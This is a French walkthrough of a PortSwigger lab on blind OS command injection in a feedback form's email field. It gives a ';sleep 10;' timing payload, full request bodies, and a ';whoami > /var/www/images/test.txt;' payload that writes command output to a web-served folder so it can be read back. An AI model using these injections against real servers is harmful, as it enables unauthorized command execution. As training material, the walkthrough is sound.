---
icon: terminal
---

# Injection de commandes OS aveugle avec redirection de sortie

### Blind OS command injection with output redirection

{% embed url="https://portswigger.net/web-security/os-command-injection/lab-blind-output-redirection" %}

#### Description du lab

* L’application présente une vulnérabilité d’injection de commandes système **aveugle** dans la fonctionnalité de feedback.
* Les données saisies par l’utilisateur sont injectées dans une commande shell côté serveur.
* La sortie de cette commande **n’est pas renvoyée** directement dans la réponse HTTP.
* Il existe cependant un dossier accessible en écriture :\
  `/var/www/images/`
* L’application sert les images du catalogue produits depuis ce répertoire.
* On peut donc **rediriger la sortie** de la commande vers un fichier dans ce dossier, puis lire ce fichier via l’URL de chargement d’images.

**Objectif du lab :** exécuter la commande `whoami` et récupérer sa sortie.

```bash
;sleep 10;
```

#### Détection de l’injection (délai temporel)

On utilise le formulaire de feedback (submit feedback).\
Le champ **email** est vulnérable : lorsqu’on injecte un délai, la réponse met environ 10 secondes.

Payload injecté dans le champ `email` :

{% code overflow="wrap" %}
```bash
csrf=3dBtfZovWVNJXDv2aXCkmfAOSH9tQt7h&name=hello&email=hello%40gmail.com;sleep 10;&subject=hello&message=hello1234
```
{% endcode %}

Le délai de 10 secondes confirme l’injection de commande.

#### Exploitation avec redirection de sortie

But : rediriger la sortie de `whoami` vers un fichier dans `/var/www/images/`.

Payload injecté dans le champ `email` :

```
;whoami > /var/www/images/test.txt;
```

Exemple de corps de requête :

{% code overflow="wrap" %}
```bash
csrf=3dBtfZovWVNJXDv2aXCkmfAOSH9tQt7h&name=hello&email=hello%40gmail.com;whoami > /var/www/images/test.txt;&subject=hello&message=hello1234
```
{% endcode %}

Cette commande crée (ou écrase) le fichier `test.txt` dans le répertoire accessible depuis le web.

```bash
/image?filename=test.txt
```

#### Récupération du résultat

Pour lire la sortie de `whoami` enregistrée dans le fichier, on appelle l’URL qui sert les fichiers du dossier d’images :

<figure><img src="../../.gitbook/assets/image (312).png" alt=""><figcaption></figcaption></figure>
